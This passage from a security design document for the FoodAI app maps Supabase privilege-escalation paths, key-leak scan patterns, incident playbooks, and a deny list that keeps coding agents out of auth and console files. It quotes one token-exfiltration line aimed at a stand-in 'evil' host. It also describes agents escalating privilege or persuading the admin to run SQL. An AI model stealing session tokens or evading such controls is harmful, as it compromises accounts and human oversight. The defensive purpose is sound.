7. select role from profiles where id =   (no role read: any signed-in user, D11)
   user.id, with the USER's token:
   - PostgREST/network error → 503 {error:"auth_unavailable"}
   - no row → 403
   - role ≠ 'super_admin' → 403
8. validate input, then act

* state-changing calls: getUser. Console GETs: getClaims if proposed P1 is accepted.
```

* **401 vs 403:** 401 means "we don't know who you are": the token is missing, malformed, invalid, expired or anonymous. Send `WWW-Authenticate: Bearer`. 403 means "we know who you are, and you may not do this". The browser treats 401 as "sign in again" and 403 as "not allowed". Never retry a 403 with a refreshed token in a loop.
* **Fail closed:** if Supabase is down or paused (Free plan projects can be paused after 7 days of low activity, per the [production checklist](https://supabase.com/docs/guides/deployment/going-into-prod)), return 401 or 503 and never 200.
* **Bodies:** `{"error":"unauthorized"}`, `{"error":"forbidden"}` or `{"error":"auth_unavailable"}`. Never echo the token, the Supabase error text or the reason a check failed.
* **Server client:** `createClient(SUPABASE_URL, SUPABASE_PUBLISHABLE_KEY, { global: { headers: { Authorization: 'Bearer ' + token } }, auth: { persistSession: false, autoRefreshToken: false } })`. Create a **new client per request**; never reuse a module-level client that has a token. The role read goes through RLS as that user, so a bug can't read another user's role.
* **No role cache across requests** (R4). This is what makes demotion take effect at once: the next console request after `role = 'user'` gets 403, even though the user's JWT is still valid. A JWT stays valid until `exp`: *"There is no way to revoke a user's access token jwt until it expires."* (reference, signOut).
* **Token lifetime:** keep the default 1 h access-token expiry. The docs say *"Most applications should use the default expiration time of 1 hour"* and *"Setting a value over 1 hour is generally discouraged"* ([sessions](https://supabase.com/docs/guides/auth/sessions)). Our role check doesn't depend on expiry, so a shorter expiry only shortens T5's window for recipe routes.
* **Sensitive actions (optional hardening):** the docs describe checking the `session_id` claim against `auth.sessions` to reject tokens from signed-out sessions. We can't read `auth.sessions` without a privileged key, so FoodAI relies on demotion instead (§7.12).

---

## 7.8 The first super_admin (D10), and why nobody can promote themselves

### 7.8.1 Bootstrap, step by step (the lead only)

Before you start, make sure the migration `supabase/migrations/20261210120000_profiles_roles.sql` (§7.6) is applied, Confirm email is on, and your Supabase account has MFA (§7.9.4).

1. **Sign up in the production app** like any user, with email + password or Continue with Google. Confirm the email.
2. **Supabase Dashboard → Authentication → Users.** Find your account and check that the email is yours and **confirmed**. Copy the **User UID**.
3. **Dashboard → SQL Editor** (it runs as the project owner, outside the app). Type the SQL yourself. Don't paste it from chat or agent output.
   ```sql
   select current_user;                              -- expect: postgres
   select u.id, u.email, u.email_confirmed_at, p.role
   from auth.users u join public.profiles p on p.id = u.id
   where u.id = '<your-uuid>';                       -- expect: your email, confirmed, role = user
   update public.profiles
   set role = 'super_admin', role_updated_at = now()
   where id = '<your-uuid>';                         -- expect: UPDATE 1
   select id, role, role_updated_at from public.profiles where role = 'super_admin';
                                                     -- expect: exactly your row
   ```
   ⚠️ The brief says the SQL Editor runs as `postgres`; the first `select` checks this. If it shows another role, stop. The guard trigger would reject the update anyway (fail closed).
4. **Check in the app:** reload the Agents page. `GET /api/agents` returns 200. A second, non-admin test account still gets 403.
5. Note the date and the UUID (not the email) in the lead's private ops log.

Nothing here needs a secret key, a function, an Edge Function or an RPC. None exists that could do it (R2).

### 7.8.2 Every escalation path we could think of, and what blocks it

| # | Path an attacker might try | Blocked by (first control → backups) |
|---|---|---|
| E1 | `PATCH /rest/v1/profiles?id=eq.<me>` with `{"role":"super_admin"}` | No `UPDATE` grant (`42501`) → no update policy (RLS) → guard trigger (T4, T11) |
| E2 | `POST /rest/v1/profiles` with a new or own `id` and `role: super_admin`, or an upsert (`Prefer: resolution=merge-duplicates`) | No `INSERT`/`UPDATE` grant → no insert policy → guard on insert → primary key on `id` (T5) |
| E3 | `DELETE` own profile, then re-create it as admin | No `DELETE` grant or policy (T6). Re-insert as in E2 |
| E4 | `signUp({ options: { data: { role: 'super_admin' } } })` | The trigger inserts the literal `'user'` and never reads metadata (T1). Functions never read metadata (R3) |
| E5 | `updateUser({ data: { role: 'super_admin' } })` (user_metadata) | Same as E4. `user_metadata` is ignored everywhere. Checker rule `NO_METADATA` |
| E6 | Set `app_metadata.role` | Users can't. The docs say `raw_app_meta_data` *"cannot be updated by the user"* ([RLS, `auth.jwt()`](https://supabase.com/docs/guides/database/postgres/row-level-security)). It needs a secret key, which doesn't exist, and FoodAI never reads it anyway |
| E7 | `POST /rest/v1/rpc/<function>` | No callable `security definer` functions: the two trigger functions have execute revoked from `public`, `anon`, `authenticated`, `service_role` (T8), and trigger functions are only meant to run as triggers. Checker rule `NO_PUBLIC_DEFINER` |
| E7b | `TRUNCATE public.profiles` (wipes everyone's role, including the admin's) | `revoke all` removes the `TRUNCATE` grant. RLS doesn't cover it (T7, W2) |
| E7c | With a leaked secret key: delete a profile, then insert it as `super_admin` | No `service_role` grants [Δ1] → guard on insert [Δ2] (T16, T17). The real control is that no secret key exists (R5) |
| E8 | GraphQL (`/graphql/v1`) mutations | ⚠️ Not tested. pg_graphql is expected to follow the same grants and RLS, and there are no write grants. Disable the GraphQL extension if unused (§7.9.1) |
| E9 | Forge a JWT with `role: service_role` or `user_role: super_admin`, `alg: none`, or HS256 signed with the public key | `getUser` checks with the Auth server. `getClaims` checks the signature against JWKS. PostgREST verifies too. FoodAI never reads roles from claims (R4). We never write our own JWT checks ([JWTs](https://supabase.com/docs/guides/auth/jwts): *"avoid implementing the algorithms yourself"*) |
| E10 | Send `X-Role: super_admin`, or `role` in a request body or query, to a function | Functions get identity only from the verified token and the role only from `profiles` |
| E11 | Get Auth to create a second profile row with a chosen id | `id` is the primary key and references `auth.users`. Only the signup trigger inserts, always as `user` |
| E12 | Sign up with the lead's email before the lead does (pre-hijacking) | Confirm email is on, so the attacker can't confirm. Step 2 checks the email is confirmed and belongs to the lead before promoting |
| E13 | Take over the lead's app account (reset email, brute force, Google account) | Exact redirect URLs (T6), Supabase rate limits, a strong unique password, MFA on the Google/email account. App-level `aal2` is a follow-up ⚠️ (F13) |
| E14 | Take over the lead's Supabase dashboard account | MFA ([security checklist](https://supabase.com/docs/guides/security/production-checklist): *"Protect your Supabase account with multi-factor authentication (MFA)"*). If you sign in with GitHub, enable GitHub 2FA |
| E15 | **The console itself:** an agent proposes a migration that promotes someone, an edit to `_lib/auth.ts`, an edit to the sign-in UI or the vendored library | Server deny list: `supabase/**`, `netlify/**`, `public/auth/**`, `public/js/auth/**`, `public/console/**`, `public/js/console/**`, `public/vendor/**`, `public/*.{js,mjs,cjs}` (no root-scope service worker), checked in `propose_change` **and** at approve. Migrations are never auto-applied (keep Supabase's GitHub "Deploy to production" integration **off**, §7.9.1) |
| E16 | The agent persuades the admin in chat to run SQL | Rule: role SQL comes only from §7.8.1 of this doc. Treat any SQL from an agent as untrusted |
| E17 | A same-origin script running in the admin's browser calls approve | Not self-promotion, but it acts **as** the admin. See T5 and F5. Approve still re-checks the allow/deny list, so it can't reach denied paths |
| E18 | Anonymous sign-in to get an `authenticated` token | Anonymous sign-ins are off. The server rejects `is_anonymous` (R6) |
| E19 | A later `security definer` "helper" function (RPC) that writes `profiles`, then call it | Doesn't exist. Review rule + checker rule `DEFINER_WRITES_PROFILES` (blocking). The guard alone would **not** stop it, because `current_user` inside is the owner (W3, §7.6.2) |
| E20 | Move an admin profile row to your own `id` (`update … set id`) | No `UPDATE` grant → guard blocks any `id` change, even for the owner (T18) |

### 7.8.3 Demotion, transfer and rotation

* **Demote** (works at once, because the role is read on every request):
  ```sql
  update public.profiles set role = 'user', role_updated_at = now() where id = '<uuid>';
  ```
* **Transfer:** promote the new admin (§7.8.1, steps 2–4), check that they can use the console, then demote the old one. Keep at least one super_admin.
* **Remove an account fully:** delete the user in Authentication → Users. Per [managing-user-data](https://supabase.com/docs/guides/auth/managing-user-data), deleting cascades to `auth.sessions` and invalidates refresh tokens, but *"cannot retroactively invalidate an access token that was already issued"*. Demotion closes the console at once anyway.
* **Monthly audit** (lead, SQL Editor):
  ```sql
  select id, role, role_updated_at from public.profiles where role = 'super_admin';
  ```
  The count and UUIDs must match the ops log. Also check that Settings → API Keys lists **no secret keys** and that legacy keys are **disabled** (§7.10), and run Security Advisor.
* **Rotation of the lead's own credentials:** change the password (the sessions doc says a session ends when *"The user changes their password or performs a security sensitive action"*), then use `signOut({ scope: 'global' })` to end sessions on every device. supabase-js defaults to `'global'`. The app's normal **Sign out** button should pass `{ scope: 'local' }` so it signs out only this device. Use global on purpose, here and in I1.

---

## 7.9 Configuration checklists

### 7.9.1 Supabase Dashboard (production project)

| ✔ | Setting | Value | Source / note |
|---|---|---|---|
| ☐ | Authentication → URL Configuration → **Site URL** | `https://<prod-site>` (not `http://localhost:3000`) | [redirect-urls](https://supabase.com/docs/guides/auth/redirect-urls): the Site URL *"is critical for email confirmations and password resets"* |
| ☐ | **Redirect URLs** | Exactly `https://<prod-site>/auth/callback`, `https://<prod-site>/auth/reset`, and `http://localhost:8888/**` (dev only) | Docs: *"we recommend setting the exact redirect URL path for your site URL in production."* **Don't** add the docs' Netlify preview example `https://**--my_org.netlify.app/**` (T6) |
| ☐ | Sign In / Providers → Email → **Confirm email** | On | [security checklist](https://supabase.com/docs/guides/security/production-checklist) |
| ☐ | **Secure email change** | On (default: *"email updates sends a confirmation link to both the user's current and new email"*) | supabase-js reference, `updateUser` |
| ☐ | Email OTP / link expiry | ≤ 3600 s | security checklist: *"Use 3600 seconds (1 hour) or lower."* |
| ☐ | **Anonymous sign-ins** | Off | R6, T12 |
| ☐ | Manual identity linking | Off unless needed ⚠️ | reference, `linkIdentity` |
| ☐ | Password requirements (minimum length, character rules, leaked-password check) | ≥ 12 characters ⚠️ | ⚠️ Setting names and plan availability not checked in the downloaded docs |
| ☐ | Providers → **Google** | Enabled; Client ID + **Client Secret entered here only** | [auth-google](https://supabase.com/docs/guides/auth/social-sign-in/auth-google) |
| ☐ | Settings → JWT signing keys | **Asymmetric** key (ECC or RSA) in use. Legacy JWT secret moved to *Previously used*, then **revoked** once all tokens have expired (*"wait at least 1 hour and 15 minutes"* with a 1 h expiry) | [signing-keys](https://supabase.com/docs/guides/auth/signing-keys) |
| ☐ | Settings → **API Keys** | One publishable key. **No secret keys** (delete any that exist; ⚠️ new projects may come with a `default` secret key). Legacy `anon`/`service_role` keys **disabled** | [api-keys](https://supabase.com/docs/guides/getting-started/api-keys): legacy keys *"stay valid until you disable them"*; [rotate-leaked-api-keys](https://supabase.com/docs/guides/security/rotate-leaked-api-keys) |
| ☐ | Sessions → access token expiry | 3600 s (default) | §7.7.2 |
| ☐ | Refresh token reuse detection | Leave on (default) | sessions: disabling it *"is generally not recommended"* |
| ☐ | Rate limits | Keep the defaults or tighten them. Our functions' `getUser` calls share one per-IP bucket (proposed P1, §7.7.1). Sign-ups/sign-ins: *"30 requests per 5 minutes"* per IP. Token endpoint: *"150 requests per 5 minutes"* per IP | [rate-limits](https://supabase.com/docs/guides/auth/rate-limits) |
| ☐ | Emails → SMTP | Custom SMTP before launch. The built-in provider sends *"2 emails per hour"*, so sign-up and reset will stall. The SMTP password is stored only in Supabase | rate-limits; production checklist |
| ☐ | CAPTCHA on sign-up/sign-in/reset | Follow-up ⚠️ | production checklist, "Abuse prevention" |
| ☐ | API settings → Exposed schemas | `public` (and `graphql_public` if GraphQL is kept). Don't add other schemas | RLS, "Use security definer functions" |
| ☐ | GraphQL extension | Disable if unused ⚠️ | E8 |
| ☐ | Realtime publication | `profiles` **not** in `supabase_realtime` | security checklist, Database |
| ☐ | Integrations → GitHub "Deploy to production" | **Off.** The production checklist recommends turning it on; FoodAI deliberately doesn't, so migrations stay a manual, human step (D10, E15) | production checklist, Deployment |
| ☐ | Security Advisor | Zero unresolved findings | api-keys, security checklist |
| ☐ | Organization → Team | The lead, plus a second owner if a trusted person exists (the checklist advises *"more than one owner"*) | security checklist |
| ☐ | Separate dev project | Recommended, so production can drop `localhost` from its redirect URLs ⚠️ (Free plan project limit not checked) | FoodAI rule |

### 7.9.2 Google Cloud (Google Auth Platform)

| ✔ | Item | Value |
|---|---|---|
| ☐ | OAuth client type | **Web application** |
| ☐ | Authorized JavaScript origins | `https://<prod-site>` only. The docs say to remove `localhost` *"when your application goes into production"* |
| ☐ | Authorized redirect URIs | Exactly `https://<project-ref>.supabase.co/auth/v1/callback` (copy it from the Supabase Google provider page). Not the Netlify site |
| ☐ | Client secret | Pasted **only** into the Supabase Dashboard. Never in Netlify env, the repo, chat, tickets or screenshots |
| ☐ | Scopes | `openid`, `.../auth/userinfo.email`, `.../auth/userinfo.profile` only. *"If you add more scopes … your application might be subject to verification"* |
| ☐ | Consent screen / branding | App name, privacy policy and terms links. Brand verification and a custom domain are recommended against phishing (docs: they make *"phishing attempts easier to spot"*) |
| ☐ | Button | Follows https://developers.google.com/identity/branding-guidelines |
| ☐ | GCP project IAM | Only the lead. MFA on that Google account |

Source: [auth-google](https://supabase.com/docs/guides/auth/social-sign-in/auth-google), "Project setup", "Setup required scopes", "Setup consent screen branding".

### 7.9.3 Netlify

| ✔ | Item | Value |
|---|---|---|
| ☐ | `SUPABASE_URL`, `SUPABASE_PUBLISHABLE_KEY` | Set (not secret). Used by functions and `/api/config` |
| ☐ | Removed env vars | `CONSOLE_PASSWORD_HASH`, `SESSION_SECRET` deleted |
| ☐ | No Supabase secret anywhere | No `SUPABASE_SECRET_KEY`, `SUPABASE_SERVICE_ROLE_KEY` or `SUPABASE_JWT_SECRET` (K4) |
| ☐ | CSP | `default-src 'self'; script-src 'self'; connect-src 'self' https://<project-ref>.supabase.co; img-src 'self' https://www.themealdb.com data:; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'`. Add `https://lh3.googleusercontent.com` to `img-src` only if avatars are shown. No `'unsafe-inline'` or `'unsafe-eval'` |
| ☐ | `Referrer-Policy` | `strict-origin-when-cross-origin` site-wide, `no-referrer` on `/auth/*`, so `?code=` never leaves in a Referer ⚠️ (confirm supabase-js removes `code` from the URL after exchange) |
| ☐ | Rate-limit rules (D4: 2) | `meals` 60/60 s, `agent-chat` 10/60 s per IP |
| ☐ | Deploy Previews | They share the production Supabase project (env in all contexts). **Don't sign in as super_admin on a preview.** Console functions 404 there (R8) |
| ☐ | Secret scanning | On |

### 7.9.4 Human accounts (the lead)

* ☐ **Supabase account:** MFA on. If you sign in with GitHub, GitHub 2FA protects Supabase too (security checklist).
* ☐ **GitHub:** 2FA with a security key or authenticator app. It controls `main` (D3) and possibly Supabase.
* ☐ **Google account** (GCP project and probably the email inbox): 2-Step Verification on.
* ☐ **Email inbox** for the super_admin account: MFA on. Whoever controls it can reset the app password.
* ☐ **Recommended follow-up ⚠️ (F13):** require MFA in the app for super_admin. Supabase encodes the level *"in the `aal` claim in the JWT"*, and *"JWTs without an `aal` claim are at the `aal1` level"*. *"Adding MFA to your app's UI does not in-and-of-itself offer a higher level of security … You also need to enforce the MFA rules in your application's database, APIs"* ([auth-mfa](https://supabase.com/docs/guides/auth/auth-mfa)). Design sketch: `requireRole('super_admin')` also requires a verified `aal === 'aal2'` claim. ⚠️ Plan availability and the claim-reading approach alongside `getUser` aren't verified.

---

## 7.10 Keys and env vars

| Name | Secret? | Where | Notes |
|---|---|---|---|
| `SUPABASE_URL` | no | Netlify env (all contexts) | Served to the browser by `/api/config` |
| `SUPABASE_PUBLISHABLE_KEY` (`sb_publishable_…`) | no | Netlify env (all contexts) | *"Safe to expose online: web page, mobile or desktop app, GitHub actions, CLIs, source code."* It reaches only what grants and RLS allow |
| Supabase secret key (`sb_secret_…`) | **yes** | **Nowhere.** Not created for FoodAI | *"It bypasses Row Level Security, so it must never leave your control"*; *"Policies never apply to a secret key, because `service_role` has the `BYPASSRLS` attribute."* |
| Legacy `anon` / `service_role` (JWTs, `eyJ…`) | `service_role`: **yes** | **Disabled** in Settings → API Keys | Deprecated *"in early 2027"* |
| Legacy JWT secret | **yes** | Revoked after moving to asymmetric keys | Anyone holding it can mint tokens |
| Google client secret | **yes** | **Supabase Dashboard only** | Never in Netlify or the repo |
| `ANTHROPIC_API_KEY`, `GITHUB_TOKEN`, `JOB_INVOKE_SECRET`, `MEALDB_API_KEY` | yes | Netlify env, production | Unchanged (doc 04) |
| `CONSOLE_PASSWORD_HASH`, `SESSION_SECRET` | — | **Removed** (D7) | Delete them from Netlify |

Quotes from [api-keys](https://supabase.com/docs/guides/getting-started/api-keys).

### 7.10.1 Detecting a leaked secret or `service_role` key

* **Pattern scan (CI, K1–K3):**
  * any `sb_secret_` followed by a key-like suffix;
  * any JWT (`eyJ….eyJ….…`) whose payload decodes to `"role":"service_role"`;
  * any use of the env names `SUPABASE_SECRET_KEY`, `SUPABASE_SECRET_KEYS` or `SUPABASE_SERVICE_ROLE_KEY` in code.

  The worked scanner is `knowledge/security-expert/examples/03-secret-leak-scan.mjs`. Test fixtures must build these strings at run time, so the repo scan stays clean.
* The docs say publishable and secret keys *"are short strings, not JWTs"*, and *"If a tool, tutorial, or AI assistant tells you to copy a long key that begins with `eyJ`, it was written for the legacy keys."* Treat any `eyJ…` Supabase key in FoodAI code as a finding.
* **Dashboard check (monthly and after any incident):** Settings → API Keys must list no secret keys, and legacy keys must be disabled. Any secret key you didn't create means **incident** (§7.12, I2).
* **Logging rules:** never log a key. The docs say: *"If you must record a key, log no more than 6 characters from the random part after its prefix"* and *"store a SHA256 hash of it instead"*.
* A secret key sent from a browser gets 401: *"Supabase matches on the `User-Agent` header"*. That doesn't stop server-side misuse.

---

## 7.11 Browser and agent-specific risks

### 7.11.1 Token storage and XSS (T5)

* supabase-js keeps the session (access + refresh token) in `localStorage`. Refresh tokens *"never expire but can only be used once"* ([sessions](https://supabase.com/docs/guides/auth/sessions)). Session time-box and inactivity timeout are *"only available on Pro Plans and up"*. So on Free, a stolen session lasts until sign-out, a password change, or reuse detection.
* Controls:
  * CSP `script-src 'self'` with no inline scripts;
  * `textContent` only, never `innerHTML` with data;
  * supabase-js vendored and pinned in `public/vendor/` (deny-listed);
  * no third-party scripts.
* CSP `connect-src` and `img-src` limit where a script can send data, but **not** top-level navigation (`location = 'https://evil/?t=' + token`). So CSP reduces exfiltration but doesn't prevent it.
* **Agent-written JS runs on the same origin as the console.** Any approved change to `public/js/*.js` (allowed) can read the admin's session or call `/api/proposals/:id/approve` with it. The deny list protects auth and console code, but not other same-origin scripts. See F5.

### 7.11.2 Agent Console deny list (server-enforced, `_lib/allowlist.ts`)

`WRITE_DENY` (deny wins), checked in `propose_change` **and** again at approve:

| Glob | Why |
|---|---|
| `.claude/**` | Agents can't rewrite their own instructions |
| `netlify/**`, `netlify.toml` | Functions, including `_lib/auth.ts` and `_lib/allowlist.ts`, run with secrets |
| `package.json`, `package-lock.json`, `scripts/**`, `.github/**` | Build-time code can read secrets |
| `**/.env*` | Secrets |
| `public/sw.js` | Can intercept every request |
| `public/*.js`, `public/*.mjs`, `public/*.cjs` (directly in `public/`) | A root-level script could be registered as a second service worker for scope `/`, replacing `/sw.js` for the auth and console pages (Argus, B1 follow-up, 2026-12-12) |
| **`supabase/**`** (D7) | Migrations, RLS, triggers, role guard |
| **`public/auth/**`, `public/js/auth/**`** (D7) | Sign-in, sign-up, reset and callback pages and logic |
| **`public/console/**`, `public/js/console/**`** (D7) | The UI that approvals happen through |
| **`public/vendor/**`** (D7) | The auth library itself |
| `public/_headers`, `public/_redirects` | Netlify routing and the CSP (F4) |
| `public/js/matching.js` | Generated copy of the server's matching module |
| `public/manifest.webmanifest` | The PWA's install identity (`id`, `start_url`, `scope`) |
| `public/js/ui.js`, `public/js/app-shell.js`, `public/css/**` | Shared code and styles that the auth and console pages load too (Argus B1, 2026-12-12) |
| `tests/helpers/**`, `vitest.config.*` | Run automatically in CI and locally, next to env vars (Argus S2) |

Every deny glob matches case-insensitively (Argus S4), so `public/Console/x.js` is refused like `public/console/x.js`.

Changes to the deny list need sign-off from security-expert and agent-console-engineer, plus the lead.

---

## 7.12 Incident response

Do the first step in every playbook within minutes. It works because roles are re-read on every request (R4).

| ID | Trigger | Steps |
|---|---|---|
| I1 | A super_admin session or device may be compromised (odd approvals, unknown `agent(...)` commits, unexpected chat spend) | 1. **Demote** the account in the SQL Editor (§7.8.3). 2. The lead signs in on a clean device, changes the password, then uses `signOut({ scope: 'global' })`. 3. Review proposals approved in the window and `git log --grep '^agent('`, and revert as needed. Netlify rollback doesn't revert `main` (doc 03). 4. Check the Blobs usage counters and the Anthropic spend. 5. Find the script source (XSS, an agent-written JS change) and fix it with a test. 6. Re-promote only after that |
| I2 | A Supabase secret key or legacy `service_role` key exists or has leaked | 1. Fix the cause. 2. Follow [rotate-leaked-api-keys](https://supabase.com/docs/guides/security/rotate-leaked-api-keys): *"For a secret key, delete it."* *"For a legacy `anon` or `service_role` key, deactivate the legacy keys."* FoodAI needs no replacement, because nothing uses a secret key. 3. For legacy `service_role`, also *"revoke the legacy JWT secret"*. 4. Audit: the super_admin list (§7.8.3), new users in `auth.users` since the leak, and the lead's account (a secret key can drive the Auth admin API). 5. Rotate the lead's password and sign out globally |
| I3 | Legacy JWT secret or a signing key has leaked | Create a new asymmetric key, rotate, then **revoke** the old one now (*"In some situations, such as an active security incident you may want to revoke the legacy JWT secret immediately."*). Supabase services stop trusting it at once. Our `getClaims` path may trust cached keys for up to ~20 minutes (*"this multi-level cache is cleared every 20 minutes"*), so redeploy functions to drop the in-memory cache. Console routes use `getUser` and aren't affected ([signing-keys](https://supabase.com/docs/guides/auth/signing-keys)) |
| I4 | An unexpected super_admin row appears | Demote it, then do I1 for the lead's own account, then I2 (how was it written?). Check Supabase Postgres logs ⚠️ (log retention on Free not checked) |
| I5 | The Google client secret has leaked | Create a new secret in Google Cloud, update it in the Supabase Google provider, then delete the old one |
| I6 | Account takeover of a normal user reported | Delete or ban the user in the Dashboard (a ban *"does not revoke existing sessions"*, so delete if needed). Recipe access is low-impact |
| I7 | The publishable key appears publicly | No action needed: it is public by design. Review RLS and grants (Security Advisor) |
| I8 | `GITHUB_TOKEN` / `ANTHROPIC_API_KEY` leak | Unchanged: doc 04 §4.5.2 / §4.5.5 and `knowledge/security-expert/docs/github-fine-grained-pat.md` |

---

## 7.13 Review verdict on the D7–D11 design and open items

**Verdict: approve with fixes.** The design closes the self-promotion paths we could find (§7.8.2, observed §7.6.3). The fixes below are needed before launch.

| ID | Sev | Finding | Fix / owner |
|---|---|---|---|
| F1 | should fix → done | D8's revoke list leaves `TRUNCATE`/`REFERENCES`/`TRIGGER`/anon `SELECT` (observed W2) | `revoke all` + `grant select`. Already in the tested migration |
| F2 | should fix → done | The guard trigger fails open if written as `security definer` (observed W1) | `security invoker`. Already in the tested migration |
| F3 | should fix | The tested migration keeps `service_role` grants, and its guard is update-only. Delete + re-insert as `super_admin` works with a leaked secret key (observed T16) | [Δ1] + [Δ2] (§7.6.2). Iris, in `01-profiles-rls.sql` and the migration |
| F4 | **blocking before launch** ⚠️ | `public/**` is agent-writable, so `public/_redirects` and `public/_headers` are too. If Netlify reads these files from the publish directory, as we recall (⚠️ not verified this session; docs.netlify.com was unreachable), an approved proposal could reroute `/auth/callback` or `/api/*`, or add or change headers | Add `public/_redirects`, `public/_headers` (and `**/_redirects`, `**/_headers`) to `WRITE_DENY`. Needs a lead decision. Rowan + Argus |
| F5 | **blocking before launch: decision needed** | Same-origin, agent-writable JS can read the super_admin session from `localStorage` and call approve (T5, E17). The deny list on auth/console paths doesn't isolate the token | Choose one: (a) serve the console from a **separate origin** whose files are all deny-listed (e.g. a second Netlify site, still within D1 ⚠️ D4 limits); (b) make the diff view flag risky patterns (`localStorage`, `sb-`, `/api/proposals`, `location=`, new `<script>`), require MFA `aal2` (F13), and limit approvals to 1/min; (c) accept the risk, document it, and rely on human review. Vera + lead |
| F6 | should fix | New projects may have a default secret key and enabled legacy keys ⚠️ | Delete the secret keys, disable legacy keys, revoke the legacy JWT secret (§7.9.1). Lead |
| F7 | should fix | Anonymous users get the `authenticated` role | Keep anonymous sign-ins off. The server rejects `is_anonymous` (R6). Iris |
| F8 | note | The Supabase production checklist recommends GitHub auto-deploy of migrations | Keep it off (E15). Lead |
| F9 | note | On Free, sessions have no time-box or idle timeout (Pro only) | Demotion is the kill switch (I1). Revisit if the plan changes |
| F10 | note | Deploy Previews use the production Supabase project | Don't sign in as admin on previews. Consider a dev project. Nell + lead |
| F11 | **blocking before launch** (carried) | Free plan has no env scopes, so agent-writable `src/`/`tests/` could run during a build with secrets | Unchanged open item. Vera + Nell |
| F12 | note | Built-in email sends 2 emails/hour | Custom SMTP before launch. Lead |
| F13 | follow-up ⚠️ | No app-level MFA for super_admin | Require `aal2` in `requireRole`. Iris + Argus |
| F14 | note | `getClaims(token)` argument form isn't in the downloaded reference ⚠️ | Check against the pinned supabase-js version. Iris |
| F15 | note | `getUser` calls from Netlify share one Supabase per-IP bucket (30 per 5 min) | Proposed P1 + phase 0 spike (decisions.md, doc 06). Security view: P1 is acceptable, because the role is still read on every request and every state-changing call still uses `getUser` |
